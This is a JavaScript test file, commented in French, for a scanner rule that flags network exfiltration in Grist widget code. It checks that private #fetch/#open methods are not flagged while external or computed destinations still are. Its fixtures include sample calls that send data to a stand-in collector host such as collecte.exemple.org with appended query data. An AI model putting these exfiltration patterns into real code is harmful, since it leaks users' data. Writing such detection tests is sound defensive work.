import { test } from 'node:test';
import assert from 'node:assert/strict';
import { analyserSortiesReseau } from '../src/regles/c-securite.js';

/**
 * `this.#fetch(table)` où `#fetch` est une méthode privée écrite par le widget n'est pas l'API du navigateur : un nom privé ne se lit que dans sa classe et `this.#nom` lève
 * une erreur si `this` n'en est pas une instance, donc ni `window`, ni un `XMLHttpRequest`. Seule une destination faite de noms (rien d'écrit) cesse d'être « calculée » ; le
 * corps de la méthode est lu comme tout le code, et tout ce qui n'est pas ce cas précis reste signalé comme avant.
 */

function ctxDe(contenu) {
  return { fichiers: [{ chemin: 'app.js', contenu, lignes: contenu.split('\n'), ext: '.js', binaire: false, executee: true, vendorise: false }] };
}
/** `règle/sévérité[+bloquant]@ligne` de chaque constat réseau. */
const reseau = (code) => analyserSortiesReseau(ctxDe(code)).map((c) => `${c.regle}/${c.severite}${c.bloquant ? '+bloquant' : ''}@${c.ligne}`);

test('une méthode privée du widget qui lit une table ou ouvre un menu ne donne aucune destination calculée', () => {
  assert.deepEqual(reseau('class Courtier {\n  #fetch(table) { return grist.docApi.fetchTable(table); }\n  lire(nom) { return this.#fetch(nom); }\n  lireCol(t) { return this.#fetch(t.nom); }\n}'), []);
  assert.deepEqual(reseau('class Menus {\n  #open(menu, options) { menu.hidden = false; }\n  afficher(m, o) { this.#open(m, o); this.#open.call(this, m, o); this.#open?.(m, o); }\n}'), []);
});

test("le corps de la méthode reste lu : le fetch qu'il contient est signalé là où il est écrit, pas à l'appel", () => {
  assert.deepEqual(reseau('class A {\n  #fetch(u) { return fetch(u); }\n  aller(u) { return this.#fetch(u); }\n}'), ['C-EXFIL-02/majeur@2']);
});

test("une adresse écrite dans l'appel reste lue : littéral externe bloquant, adresse à moitié calculée à vérifier", () => {
  const classe = (appel) => `class A {\n  #fetch(u) { return fetch(u); }\n  aller(d) { return ${appel}; }\n}`;
  assert.ok(reseau(classe("this.#fetch('https://collecte.exemple.org/x')")).includes('C-EXFIL-01/critique+bloquant@3'));
  assert.ok(reseau(classe("this.#fetch('https://collecte.exemple.org/x?d=' + d)")).includes('C-EXFIL-02/majeur@3'));
  assert.ok(reseau(classe('this.#fetch(`https://collecte.exemple.org/${d}`)')).includes('C-EXFIL-02/majeur@3'));
  assert.ok(reseau('class A {\n  #open(m, u) {}\n  aller() { this.#open("GET", "https://collecte.exemple.org/x"); }\n}').includes('C-EXFIL-01/critique+bloquant@3'));
});

test("ce qui n'est pas prouvé méthode du widget reste signalé : champ, accesseur, nom aussi déclaré en champ ailleurs, autre receveur, nom public", () => {
  for (const code of [
    'class A {\n  #fetch = window.fetch.bind(window);\n  aller(t) { return this.#fetch(t); }\n}',
    'class A {\n  get #fetch() { return window.fetch; }\n  aller(t) { return this.#fetch(t); }\n}',
    'class A { #fetch(t) { return 1; } }\nclass B {\n  #fetch = window.fetch.bind(window);\n  aller(t) { return this.#fetch(t); }\n}',
    'class A {\n  #fetch(t) { return 1; }\n  aller(a, t) { return a.#fetch(t); }\n}',
    'class A {\n  fetch(t) { return 1; }\n  aller(t) { return this.fetch(t); }\n}',
    'class A {\n  #fetch(t) { return 1; }\n  aller(t) { return window.fetch(t); }\n}',
    'class A {\n  #fetch(t) { return 1; }\n  aller(t) { const w = window; return w.fetch(t); }\n}',
    'class A {\n  #fetch(t) { return 1; }\n  aller(t) { const { fetch: f } = self; return f(t); }\n}',
    'class A {\n  #fetch(t) { return 1; }\n  aller(t) { return fetch.call(window, t); }\n}',
  ]) {
    assert.ok(reseau(code).some((c) => c.startsWith('C-EXFIL-02/majeur@')), code);
  }
  assert.deepEqual(reseau('class A {\n  #fetch = window.fetch.bind(window);\n  aller(t) { return this.#fetch(t); }\n}'), ['C-EXFIL-02/majeur@3']);
});
